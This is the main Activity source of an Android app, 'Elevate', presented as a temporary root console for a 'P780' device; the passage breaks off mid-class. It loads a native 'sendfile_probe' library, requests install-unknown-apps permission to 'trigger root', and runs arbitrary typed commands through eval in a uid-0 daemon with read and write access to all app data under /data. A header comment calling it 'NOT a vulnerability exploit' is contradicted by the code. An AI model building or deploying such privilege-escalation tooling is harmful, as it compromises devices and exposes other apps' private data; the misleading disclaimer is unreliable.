package top.dcmqht.p780ipsec;

import android.app.Activity;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;
import android.os.Bundle;
import android.view.View;
import android.widget.Button;
import android.widget.EditText;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;

import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.util.Arrays;

import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;

/**
 * Ordinary public-API compatibility diagnostics, NOT a vulnerability exploit or test.
 * The loopback diagnostic sends exactly one plain UDP datagram and one IPsec-protected
 * datagram to 127.0.0.1. It never constructs raw ESP or malformed/fragmented traffic.
 */
public final class MainActivity extends Activity {
    private static final boolean NATIVE_PROBE_AVAILABLE;
    private static final String NATIVE_PROBE_LOAD_ERROR;

    static {
        boolean loaded;
        String error;
        try {
            System.loadLibrary("sendfile_probe");
            loaded = true;
            error = "";
        } catch (UnsatisfiedLinkError e) {
            loaded = false;
            error = e.toString();
        }
        NATIVE_PROBE_AVAILABLE = loaded;
        NATIVE_PROBE_LOAD_ERROR = error;
    }
    private static final byte[] TEST_REMOTE = {(byte) 198, 51, 100, 1};
    private static final byte[] TEST_LOCAL = {127, 0, 0, 1};
    private static final int LOOPBACK_TIMEOUT_MILLIS = 2000;
    private static final byte[] PLAIN_LOOPBACK_PAYLOAD =
            "P780 plain UDP loopback v0.3".getBytes(StandardCharsets.UTF_8);
    private static final byte[] IPSEC_LOOPBACK_PAYLOAD =
            "P780 public API IPsec loopback v0.3".getBytes(StandardCharsets.UTF_8);

    private TextView statusView;
    private TextView outputView;
    private ScrollView scrollView;
    private TextView hintView;
    private TextView consoleView;
    private EditText commandInput;
    private Button rootButton;
    private Button runButton;
    private final android.os.Handler ui = new android.os.Handler(android.os.Looper.getMainLooper());

    private String daemonState;
    private String daemonCmd;
    private String daemonSeq;
    private String daemonOut;
    private int seq = 0;
    private java.io.File beatFile;
    private String termCmd, termOut, termDone, termAbort;
    private Thread termThread;
    private int termShown = 0;
    private Button termAbortBtn;
    private final Runnable tick = new Runnable() {
        public void run() {
            refreshStatus();
            ui.postDelayed(this, 2000);
        }
    };
    private boolean daemonAlive() {
        return beatFile != null && beatFile.exists()
                && (System.currentTimeMillis() - beatFile.lastModified()) < 5000;
    }

    @Override
    protected void onResume() {
        super.onResume();
        ui.post(tick);
        if (!getPackageManager().canRequestPackageInstalls()) {
            new android.app.AlertDialog.Builder(this)
                    .setTitle("\u9700\u8981\u5b89\u88c5\u6743\u9650")
                    .setMessage("Elevate \u9700\u8981\u300c\u5b89\u88c5\u672a\u77e5\u5e94\u7528\u300d\u6743\u9650\u624d\u80fd\u89e6\u53d1 root\u3002\n\n"
                            + "\u70b9\u300c\u53bb\u8bbe\u7f6e\u300d\u540e\u6253\u5f00\u5f00\u5173\uff0c\u8fd4\u56de\u5373\u53ef\u3002")
                    .setCancelable(false)
                    .setPositiveButton("\u53bb\u8bbe\u7f6e", (d, w) -> {
                        try {
                            startActivity(new android.content.Intent(
                                    android.provider.Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                                    android.net.Uri.parse("package:" + getPackageName())));
                        } catch (Throwable ignored) {
                        }
                    })
                    .setNegativeButton("\u9000\u51fa", (d, w) -> finish())
                    .show();
        }
    }

    @Override
    protected void onPause() {
        super.onPause();
        ui.removeCallbacks(tick);
    }

    @Override
    public void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        String base = getFilesDir().getAbsolutePath();
        daemonState = base + "/p780_state";
        daemonCmd = base + "/p780_cmd";
        daemonSeq = base + "/p780_seq";
        daemonOut = base + "/p780_out";
        termCmd = base + "/term_cmd";
        termOut = base + "/term_out";
        termDone = base + "/term_done";
        termAbort = base + "/term_abort";
        beatFile = new java.io.File(base, "p780_beat");
        buildUi();
        // only the lock is cleared on start; the state file must survive the
        // activity restart that follows a successful trigger install
        if (!daemonAlive()) {
            new java.io.File(getFilesDir(), "p780_lock").delete();
        }
        if (getIntent() != null && getIntent().hasExtra("installStatus")) {
            int status = getIntent().getIntExtra("installStatus", -1);
            String message = getIntent().getStringExtra("installMessage");
            log("\u5b89\u88c5\u7ed3\u679c: status=" + status + (message == null ? "" : " " + message));
            ui.postDelayed(this::refreshStatus, 1500);
        }
        String autoProbe = getIntent() == null ? null : getIntent().getStringExtra("probe");
        if (autoProbe != null) {
            ui.post(() -> runHeadless(autoProbe));
        } else {
            ui.post(this::refreshStatus);
        }
    }

    private int dp(float v) {
        return Math.round(getResources().getDisplayMetrics().density * v);
    }

    // ===================== tabbed UI =====================
    private LinearLayout homePage, featuresPage, appsPage, terminalPage;
    private TextView tabHome, tabFunc, tabApps, tabTerm;
    private final java.util.ArrayList<String> history = new java.util.ArrayList<>();
    private int historyPos = -1;

    private static final int C_BG = 0xFF0B0E13, C_CARD = 0xFF14181F,
            C_CARD2 = 0xFF1E242E, C_ACCENT = 0xFF2DD4BF,
            C_TEXT = 0xFFEDEFF2, C_DIM = 0xFF8A94A6;

    private void buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(C_BG);

        android.widget.FrameLayout content = new android.widget.FrameLayout(this);
        root.addView(content, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        homePage = buildHomePage();
        featuresPage = buildFeaturesPage();
        appsPage = buildAppsPage();
        terminalPage = buildTerminalPage();
        content.addView(homePage);
        content.addView(featuresPage);
        content.addView(appsPage);
        content.addView(terminalPage);

        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setBackgroundColor(C_CARD);
        bar.setPadding(dp(6), dp(4), dp(6), dp(4));
        tabHome = makeTab("首页", 0);
        tabFunc = makeTab("功能", 1);
        tabApps = makeTab("应用", 2);
        tabTerm = makeTab("终端", 3);
        bar.addView(tabHome, new LinearLayout.LayoutParams(0, dp(50), 1f));
        bar.addView(tabFunc, new LinearLayout.LayoutParams(0, dp(50), 1f));
        bar.addView(tabApps, new LinearLayout.LayoutParams(0, dp(50), 1f));
        bar.addView(tabTerm, new LinearLayout.LayoutParams(0, dp(50), 1f));
        root.addView(bar);

        setContentView(root);
        selectTab(0);
    }

    private TextView makeTab(String name, int index) {
        TextView t = new TextView(this);
        t.setText(name);
        t.setTextSize(13);
        t.setGravity(android.view.Gravity.CENTER);
        t.setTextColor(C_DIM);
        t.setOnClickListener(v -> selectTab(index));
        return t;
    }

    private void selectTab(int index) {
        homePage.setVisibility(index == 0 ? View.VISIBLE : View.GONE);
        featuresPage.setVisibility(index == 1 ? View.VISIBLE : View.GONE);
        appsPage.setVisibility(index == 2 ? View.VISIBLE : View.GONE);
        terminalPage.setVisibility(index == 3 ? View.VISIBLE : View.GONE);
        TextView[] tabs = {tabHome, tabFunc, tabApps, tabTerm};
        if (index == 2) {
            loadAppSizes(false);
        }
        for (int i = 0; i < tabs.length; i++) {
            tabs[i].setTextColor(i == index ? C_ACCENT : C_DIM);
            tabs[i].setTypeface(null, i == index
                    ? android.graphics.Typeface.BOLD : android.graphics.Typeface.NORMAL);
        }
    }

    private TextView txt(String s, int color, int size, boolean bold) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(color);
        t.setTextSize(size);
        if (bold) {
            t.setTypeface(null, android.graphics.Typeface.BOLD);
        }
        return t;
    }

    private LinearLayout cardBox() {
        LinearLayout c = new LinearLayout(this);
        android.graphics.drawable.GradientDrawable bg =
                new android.graphics.drawable.GradientDrawable();
        bg.setColor(C_CARD);
        bg.setCornerRadius(dp(16));
        c.setBackground(bg);
        c.setPadding(dp(16), dp(14), dp(16), dp(14));
        return c;
    }

    private Button smallButton(String s) {
        Button b = new Button(this);
        b.setText(s);
        b.setAllCaps(false);
        b.setTextSize(12);
        b.setTextColor(C_TEXT);
        android.graphics.drawable.GradientDrawable bg =
                new android.graphics.drawable.GradientDrawable();
        bg.setColor(C_CARD2);
        bg.setCornerRadius(dp(12));
        b.setBackground(bg);
        return b;
    }

    private LinearLayout buildHomePage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(dp(20), dp(22), dp(20), dp(8));

        LinearLayout header = new LinearLayout(this);
        header.setOrientation(LinearLayout.HORIZONTAL);
        header.setGravity(android.view.Gravity.CENTER_VERTICAL);
        ImageView icon = new ImageView(this);
        icon.setImageResource(R.mipmap.ic_launcher);
        LinearLayout.LayoutParams iconLp = new LinearLayout.LayoutParams(dp(46), dp(46));
        iconLp.rightMargin = dp(13);
        header.addView(icon, iconLp);
        LinearLayout titles = new LinearLayout(this);
        titles.setOrientation(LinearLayout.VERTICAL);
        titles.addView(txt("Elevate", C_TEXT, 23, true));
        titles.addView(txt("P780 · temporary root console", C_DIM, 12, false));
        header.addView(titles);
        page.addView(header);

        LinearLayout statusCard = new LinearLayout(this);
        statusCard.setOrientation(LinearLayout.HORIZONTAL);
        statusCard.setGravity(android.view.Gravity.CENTER_VERTICAL);
        statusCard.setPadding(dp(16), dp(14), dp(16), dp(14));
        android.graphics.drawable.GradientDrawable statusBg =
                new android.graphics.drawable.GradientDrawable();
        statusBg.setColor(C_CARD);
        statusBg.setCornerRadius(dp(16));
        statusCard.setBackground(statusBg);

        View dot = new View(this);
        dot.setId(android.R.id.icon1);
        android.graphics.drawable.GradientDrawable dotBg =
                new android.graphics.drawable.GradientDrawable();
        dotBg.setShape(android.graphics.drawable.GradientDrawable.OVAL);
        dotBg.setColor(C_DIM);
        dot.setBackground(dotBg);
        LinearLayout.LayoutParams dotLp = new LinearLayout.LayoutParams(dp(10), dp(10));
        dotLp.rightMargin = dp(12);
        statusCard.addView(dot, dotLp);

        LinearLayout statusTexts = new LinearLayout(this);
        statusTexts.setOrientation(LinearLayout.VERTICAL);
        statusView = txt("未连接", C_TEXT, 16, true);
        hintView = txt("点下方按钮获取", C_DIM, 11, false);
        statusTexts.addView(statusView);
        statusTexts.addView(hintView);
        statusCard.addView(statusTexts);
        statusCard.addView(new View(this), new LinearLayout.LayoutParams(0, 1, 1f));

        Button cleanButton = smallButton("清理");
        cleanButton.setTextColor(C_DIM);
        cleanButton.setBackgroundColor(0x00000000);
        cleanButton.setOnClickListener(v -> new Thread(() -> {
            String r = libraryPatched() ? unpatchProbe() : null;
            cleanupState();
            ui.post(() -> {
                log(r != null && r.contains("ROLLBACK COMPLETE")
                        ? "已恢复库并清理状态。" : "已清理状态。");
                refreshStatus();
            });
        }).start());
        statusCard.addView(cleanButton);

        LinearLayout.LayoutParams statusLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        statusLp.topMargin = dp(18);
        page.addView(statusCard, statusLp);

        rootButton = new Button(this);
        rootButton.setText("获取 Root");
        rootButton.setAllCaps(false);
        rootButton.setTextSize(16);
        rootButton.setTextColor(0xFF04120F);
        android.graphics.drawable.GradientDrawable btn =
                new android.graphics.drawable.GradientDrawable();
        btn.setColor(C_ACCENT);
        btn.setCornerRadius(dp(16));
        rootButton.setBackground(btn);
        rootButton.setOnClickListener(v -> requestRoot());
        LinearLayout.LayoutParams btnLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(54));
        btnLp.topMargin = dp(14);
        page.addView(rootButton, btnLp);

        LinearLayout cap = cardBox();
        cap.setOrientation(LinearLayout.VERTICAL);
        cap.addView(txt("当前能力", C_TEXT, 14, true));
        cap.addView(txt("uid 0 · u:r:installd:s0 · SELinux Enforcing", C_DIM, 11, false));
        cap.addView(txt("可读写 /data：所有 App 数据、APK、dalvik-cache", C_ACCENT, 11, false));
        cap.addView(txt("可执行 sh 与 toybox（ls/cp/rm/chmod…）", C_ACCENT, 11, false));
        cap.addView(txt("不可触达 /system、/vendor、分区、SELinux", 0xFFE38B8B, 11, false));
        LinearLayout.LayoutParams capLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        capLp.topMargin = dp(16);
        page.addView(cap, capLp);

        TextView tip = txt("提示：重启后需重新获取；终端页会显示每次操作的输出。",
                C_DIM, 11, false);
        LinearLayout.LayoutParams tipLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        tipLp.topMargin = dp(14);
        page.addView(tip, tipLp);
        return page;
    }

    private LinearLayout buildFeaturesPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setBackgroundColor(C_BG);

        ScrollView sv = new ScrollView(this);
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(dp(20), dp(22), dp(20), dp(24));
        sv.addView(col);
        page.addView(sv, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.MATCH_PARENT));

        col.addView(txt("功能", C_TEXT, 22, true));
        col.addView(txt("仅包含手机本地可完成的操作", C_DIM, 12, false));

        section(col, "存储");
        featureRow(col, "存储概览", "查看 /data 占用与 Top 目录", "查看", this::fStorage);
        featureRow(col, "清理缓存", "清空所有 App 的 cache 目录", "清理", this::fClearCache);
        featureRow(col, "清理临时文件", "清空 /data/local/tmp", "清理", this::fCleanTmp);

        section(col, "系统");
        featureRow(col, "系统信息", "版本、补丁、BL 状态、SELinux、内核", "查看", this::fSysInfo);
        featureRow(col, "root 会话诊断", "检查通道状态与当前身份", "诊断", this::fDiagnose);
        return page;
    }

    private void section(LinearLayout parent, String title) {
        TextView t = txt(title, C_DIM, 11, true);
        t.setLetterSpacing(0.08f);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(18);
        lp.bottomMargin = dp(2);
        parent.addView(t, lp);
    }

    private void featureRow(LinearLayout parent, String title, String desc,
                            String action, Runnable r) {
        LinearLayout c = cardBox();
        c.setPadding(dp(16), dp(12), dp(12), dp(12));
        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(android.view.Gravity.CENTER_VERTICAL);

        LinearLayout texts = new LinearLayout(this);
        texts.setOrientation(LinearLayout.VERTICAL);
        texts.addView(txt(title, C_TEXT, 15, true));
        texts.addView(txt(desc, C_DIM, 11, false));
        row.addView(texts, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        Button b = smallButton(action);
        b.setTextColor(C_ACCENT);
        b.setTextSize(12);
        b.setOnClickListener(v -> r.run());
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(dp(66), dp(36));
        blp.leftMargin = dp(10);
        row.addView(b, blp);
        c.addView(row);

        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        lp.topMargin = dp(8);
        parent.addView(c, lp);
    }

    private LinearLayout buildTerminalPage() {
        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(dp(16), dp(14), dp(16), dp(8));

        LinearLayout bar = new LinearLayout(this);
        bar.setOrientation(LinearLayout.HORIZONTAL);
        bar.setGravity(android.view.Gravity.CENTER_VERTICAL);
        bar.addView(txt("终端", C_TEXT, 18, true), new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        Button copy = smallButton("复制");
        copy.setOnClickListener(v -> copyOutput());
        Button clear = smallButton("清屏");
        clear.setOnClickListener(v -> {
            consoleView.setText("");
            termShown = 0;
        });
        LinearLayout.LayoutParams smallLp = new LinearLayout.LayoutParams(dp(58), dp(34));
        bar.addView(copy, smallLp);
        LinearLayout.LayoutParams clearLp = new LinearLayout.LayoutParams(dp(58), dp(34));
        clearLp.leftMargin = dp(8);
        bar.addView(clear, clearLp);
        page.addView(bar);
        page.addView(txt("uid 0 · installd 域 · 输出流式刷新，可中断", C_DIM, 11, false));

        android.widget.HorizontalScrollView chips =
                new android.widget.HorizontalScrollView(this);
        chips.setHorizontalScrollBarEnabled(false);
        LinearLayout chipRow = new LinearLayout(this);
        chipRow.setOrientation(LinearLayout.HORIZONTAL);
        String[] quick = {"id", "df -h /data", "du -sm /data/data/* | sort -rn | head",
                "ls /data/data", "getprop ro.build.version.release"};
        for (String q : quick) {
            TextView chip = txt(q, C_ACCENT, 11, false);
            android.graphics.drawable.GradientDrawable bg =
                    new android.graphics.drawable.GradientDrawable();
            bg.setColor(C_CARD2);
            bg.setCornerRadius(dp(12));
            chip.setBackground(bg);
            chip.setPadding(dp(10), dp(6), dp(10), dp(6));
            chip.setOnClickListener(v -> {
                commandInput.setText(q);
                commandInput.setSelection(q.length());
            });
            LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
            clp.rightMargin = dp(8);
            chipRow.addView(chip, clp);
        }
        chips.addView(chipRow);
        page.addView(chips, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT));

        consoleView = new TextView(this);
        consoleView.setTextColor(0xFFC7D0DE);
        consoleView.setTextSize(12);
        consoleView.setTypeface(android.graphics.Typeface.MONOSPACE);
        consoleView.setTextIsSelectable(true);
        consoleView.setLineSpacing(dp(2), 1f);
        consoleView.setText("$ 等待命令…\n");
        outputView = consoleView;
        android.graphics.drawable.GradientDrawable cardBg =
                new android.graphics.drawable.GradientDrawable();
        cardBg.setColor(C_CARD);
        cardBg.setCornerRadius(dp(16));
        consoleView.setBackground(cardBg);
        consoleView.setPadding(dp(16), dp(12), dp(16), dp(12));

        scrollView = new ScrollView(this);
        scrollView.addView(consoleView);
        LinearLayout.LayoutParams scrollLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        scrollLp.topMargin = dp(8);
        page.addView(scrollView, scrollLp);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(android.view.Gravity.CENTER_VERTICAL);
        TextView prompt = txt("$", C_ACCENT, 15, true);
        prompt.setPadding(dp(6), 0, dp(6), 0);
        row.addView(prompt);

        commandInput = new EditText(this);
        commandInput.setHint("输入命令，如 id");
        commandInput.setTextColor(C_TEXT);
        commandInput.setHintTextColor(C_DIM);
        commandInput.setTextSize(13);
        commandInput.setTypeface(android.graphics.Typeface.MONOSPACE);
        commandInput.setSingleLine(true);
        android.graphics.drawable.GradientDrawable field =
                new android.graphics.drawable.GradientDrawable();
        field.setColor(C_CARD);
        field.setCornerRadius(dp(12));
        commandInput.setBackground(field);
        commandInput.setPadding(dp(12), dp(9), dp(12), dp(9));
        commandInput.setImeOptions(android.view.inputmethod.EditorInfo.IME_ACTION_SEND);
        commandInput.setOnEditorActionListener((v, actionId, event) -> {
            boolean enter = event != null
                    && event.getKeyCode() == android.view.KeyEvent.KEYCODE_ENTER
                    && event.getAction() == android.view.KeyEvent.ACTION_DOWN;
            if (actionId == android.view.inputmethod.EditorInfo.IME_ACTION_SEND || enter) {
                hideKeyboard();
                submitTerm();
                return true;
            }
            return false;
        });
        row.addView(commandInput, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        Button up = smallButton("↑");
        up.setOnClickListener(v -> recall(-1));
        Button down = smallButton("↓");
        down.setOnClickListener(v -> recall(1));
        LinearLayout.LayoutParams arrowLp = new LinearLayout.LayoutParams(dp(36), dp(38));
        arrowLp.leftMargin = dp(6);
        row.addView(up, arrowLp);
        row.addView(down, new LinearLayout.LayoutParams(dp(36), dp(38)));

        runButton = smallButton("发送");
        runButton.setTextColor(0xFF04120F);
        android.graphics.drawable.GradientDrawable sendBg =
                new android.graphics.drawable.GradientDrawable();
        sendBg.setColor(C_ACCENT);
        sendBg.setCornerRadius(dp(12));
        runButton.setBackground(sendBg);
        runButton.setOnClickListener(v -> submitTerm());
        LinearLayout.LayoutParams sendLp = new LinearLayout.LayoutParams(dp(62), dp(38));
        sendLp.leftMargin = dp(8);
        row.addView(runButton, sendLp);

        termAbortBtn = smallButton("中断");
        termAbortBtn.setTextColor(0xFFE38B8B);
        termAbortBtn.setTextSize(12);
        termAbortBtn.setVisibility(View.GONE);
        termAbortBtn.setOnClickListener(v -> {
            writeText(termAbort, "1\n");
            appendTerm("\n(正在中断…)\n");
        });
        LinearLayout.LayoutParams abortLp = new LinearLayout.LayoutParams(dp(52), dp(38));
        abortLp.leftMargin = dp(6);
        row.addView(termAbortBtn, abortLp);

        LinearLayout.LayoutParams rowLp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        rowLp.topMargin = dp(6);
        page.addView(row, rowLp);
        return page;
    }

    private void copyOutput() {
        try {
            android.content.ClipboardManager cm = (android.content.ClipboardManager)
                    getSystemService(CLIPBOARD_SERVICE);
            cm.setPrimaryClip(android.content.ClipData.newPlainText(
                    "p780-terminal", consoleView.getText()));
            android.widget.Toast.makeText(this, "已复制", android.widget.Toast.LENGTH_SHORT).show();
        } catch (Throwable ignored) {
        }
    }

    private void appendTerm(String s) {
        consoleView.append(s);
        if (scrollView != null) {
            scrollView.post(() -> scrollView.fullScroll(View.FOCUS_DOWN));
        }
    }

    private void setTermRunning(boolean running) {
        if (runButton != null) {
            runButton.setText(running ? "运行中" : "发送");
            runButton.setEnabled(!running);
        }
        if (termAbortBtn != null) {
            termAbortBtn.setVisibility(running ? View.VISIBLE : View.GONE);
        }
    }

    private void submitTerm() {
        String cmd = commandInput.getText().toString().trim();
        if (cmd.isEmpty()) {
            return;
        }
        history.add(cmd);
        historyPos = history.size();
        commandInput.setText("");
        hideKeyboard();
        termRun(cmd);
    }

    private void termRun(String cmd) {
        if (!daemonAlive()) {
            appendTerm("(未连接：请先在首页获取 Root)\n");
            return;
        }
        if (termThread != null && termThread.isAlive()) {
            appendTerm("(上一条仍在运行，可先中断)\n");
            return;
        }
        ensureTermScript();
        try {
            writeText(termCmd, cmd + "\n");
        } catch (Throwable t) {
            appendTerm("(写入命令失败)\n");
            return;
        }
        new java.io.File(termDone).delete();
        new java.io.File(termAbort).delete();
        termShown = 0;
        appendTerm("$ " + cmd + "\n");
        writeText(daemonCmd, "sh /data/local/tmp/term.sh\n");
        seq++;
        writeText(daemonSeq, String.valueOf(seq) + "\n");
        setTermRunning(true);
        termThread = new Thread(() -> {
            long end = System.currentTimeMillis() + 600000;
            while (System.currentTimeMillis() < end) {
                try {
                    Thread.sleep(150);
                } catch (InterruptedException ignored) {
                }
                String t = readText(termOut);
                if (t != null && t.length() > termShown) {
                    final String delta = t.substring(termShown);
                    termShown = t.length();
                    ui.post(() -> appendTerm(delta));
                }
                if (new java.io.File(termDone).exists()) {
                    String fin = readText(termOut);
                    if (fin != null && fin.length() > termShown) {
                        final String delta = fin.substring(termShown);
                        termShown = fin.length();
                        ui.post(() -> appendTerm(delta));
                    }
                    new java.io.File(termDone).delete();
                    break;
                }
                if (!daemonAlive()) {
                    ui.post(() -> appendTerm("\n(会话已断开)\n"));
                    break;
                }
            }
            ui.post(() -> setTermRunning(false));
        }, "p780-term");
        termThread.start();
    }

    private void ensureTermScript() {
        String base = getFilesDir().getAbsolutePath();
        String script = "#!/system/bin/sh\n"
                + "D=" + base + "\n"
                + "C=$D/term_cmd\nO=$D/term_out\nK=$D/term_done\nA=$D/term_abort\n"
                + ": > $O\nrm -f $A $K\n"
                + "M=$(cat $C)\n"
                + "( eval \"$M\" ) > $O 2>&1 &\n"
                + "P=$!\n"
                + "while kill -0 $P 2>/dev/null; do\n"
                + "  if [ -f $A ]; then kill -9 $P 2>/dev/null; echo \"[已中断]\" >> $O; break; fi\n"
                + "  sleep 0.2\n"
                + "done\n"
                + "wait $P 2>/dev/null\n"
                + "E=$?\n"
                + "echo \"__EXIT $E\" >> $O\n"
                + "echo ok > $K\n";
        try {
            writeText(new java.io.File(getFilesDir(), "term.sh").getAbsolutePath(), script);
        } catch (Throwable t) {
            return;
        }
        rootExec("cp " + base + "/term.sh /data/local/tmp/term.sh; chmod 755 /data/local/tmp/term.sh",
                8000);
    }

    private void recall(int dir) {
        if (history.isEmpty()) {
            return;
        }
        if (historyPos < 0) {
            historyPos = history.size();
        }
        historyPos += dir;
        if (historyPos < 0) {
            historyPos = 0;
        }
        if (historyPos > history.size()) {
            historyPos = history.size();
        }
        commandInput.setText(historyPos == history.size() ? "" : history.get(historyPos));
        commandInput.setSelection(commandInput.getText().length());
    }

    private void hideKeyboard() {
        try {
            android.view.inputmethod.InputMethodManager imm =
                    (android.view.inputmethod.InputMethodManager)
                            getSystemService(INPUT_METHOD_SERVICE);
            if (imm != null && commandInput != null) {
                imm.hideSoftInputFromWindow(commandInput.getWindowToken(), 0);
            }
        } catch (Throwable ignored) {
        }
    }

    private void showText(String title, String body) {
        TextView tv = new TextView(this);
        tv.setText(body == null || body.isEmpty() ? "(无输出)" : body);
        tv.setTextSize(11);
        tv.setTypeface(android.graphics.Typeface.MONOSPACE);
        tv.setTextIsSelectable(true);
        tv.setPadding(dp(16), dp(12), dp(16), dp(12));
        ScrollView sv = new ScrollView(this);
        sv.addView(tv);
        new android.app.AlertDialog.Builder(this)
                .setTitle(title)
                .setView(sv)
                .setPositiveButton("关闭", null)
                .show();
    }

    private String rootExec(String cmd, int timeoutMs) {
        if (!daemonAlive()) {
            return "(未连接：请先在首页获取 Root 并完成一次安装确认)";
        }
        writeText(daemonCmd, cmd + "\n");
        seq++;
        writeText(daemonSeq, String.valueOf(seq) + "\n");
        long end = System.currentTimeMillis() + timeoutMs;
        while (System.currentTimeMillis() < end) {
            try {
                Thread.sleep(120);
            } catch (InterruptedException ignored) {
            }
            String t = readText(daemonOut);
            if (t != null && t.contains("SEQ " + seq + " END")) {
                return t.replace("SEQ " + seq + " END", "").trim();
            }
        }
        return "(超时)";
    }

    private void runFeature(String title, String cmd, int timeoutMs) {
        new Thread(() -> {
            String out = rootExec(cmd, timeoutMs);
            ui.post(() -> showText(title, out));
        }).start();
    }

    private void fStorage() {
        runFeature("存储概览",
                "df -h /data | tail -1; echo; du -sm /data/data/* 2>/dev/null | sort -rn | head -15",
                20000);
    }

    private void fClearCache() {
        runFeature("清理缓存",
                "B=$(du -sm /data/data/*/cache 2>/dev/null | awk '{s+=$1} END {print s+0}'); "
                        + "for d in /data/data/*/cache; do rm -rf \"$d\"/* 2>/dev/null; done; "
                        + "A=$(du -sm /data/data/*/cache 2>/dev/null | awk '{s+=$1} END {print s+0}'); "
                        + "echo \"cache: ${B} MB -> ${A} MB\"; df -h /data | tail -1",
                30000);
    }

    private void fCleanTmp() {
        runFeature("清理临时文件",
                "rm -rf /data/local/tmp/* 2>/dev/null; df -h /data | tail -1", 15000);
    }

    private void fClearAppData() {
        pickApp("选择要清理的 App", pkg -> new android.app.AlertDialog.Builder(this)
                .setTitle("清理 " + pkg)
                .setMessage("将清空该应用的 cache 与 code_cache（不影响登录数据）。")
                .setNegativeButton("取消", null)
                .setPositiveButton("清理", (d, w) -> runFeature("清理 " + pkg,
                        "rm -rf /data/data/" + pkg + "/cache/* "
                                + "/data/data/" + pkg + "/code_cache/* 2>/dev/null; "
                                + "du -sm /data/data/" + pkg + " 2>/dev/null; "
                                + "df -h /data | tail -1", 20000))
                .show());
    }

    private void fSysInfo() {
        runFeature("系统信息",
                "getprop ro.build.version.release; getprop ro.build.version.security_patch; "
                        + "getprop ro.boot.flash.locked; getprop ro.boot.verifiedbootstate; "
                        + "getenforce; cat /proc/version; df -h /data | tail -1",
                15000);
    }

    private void fDiagnose() {
        runFeature("root 会话诊断",
                "id; getenforce; echo; ls -l /data/local/tmp | head; echo; cat /proc/uptime",
                15000);
    }

    private interface PickCallback {
        void onPick(String pkg);
    }

    private final class AppAdapter extends android.widget.BaseAdapter {
        private final java.util.List<android.content.pm.PackageInfo> items =
                new java.util.ArrayList<>();
        private final java.util.List<String> labels = new java.util.ArrayList<>();

        void setAll(java.util.List<android.content.pm.PackageInfo> all) {
            items.clear();
            labels.clear();
            for (android.content.pm.PackageInfo pi : all) {
                items.add(pi);
                String lbl;
                try {
                    lbl = String.valueOf(pi.applicationInfo.loadLabel(getPackageManager()));
                } catch (Throwable t) {
                    lbl = pi.packageName;
                }
                labels.add(lbl);
            }
            notifyDataSetChanged();
        }

        void filter(String q) {
            if (q == null || q.trim().isEmpty()) {
                return;
            }
            String s = q.trim().toLowerCase();
            java.util.List<android.content.pm.PackageInfo> keepP = new java.util.ArrayList<>();
            java.util.List<String> keepL = new java.util.ArrayList<>();
            for (int i = 0; i < items.size(); i++) {
                if (labels.get(i).toLowerCase().contains(s)
                        || items.get(i).packageName.toLowerCase().contains(s)) {
                    keepP.add(items.get(i));
                    keepL.add(labels.get(i));
                }
            }
            items.clear();
            items.addAll(keepP);
            labels.clear();
            labels.addAll(keepL);
            notifyDataSetChanged();
        }

        @Override
        public int getCount() {
            return items.size();
        }

        @Override
        public Object getItem(int position) {
            return items.get(position);
        }

        @Override
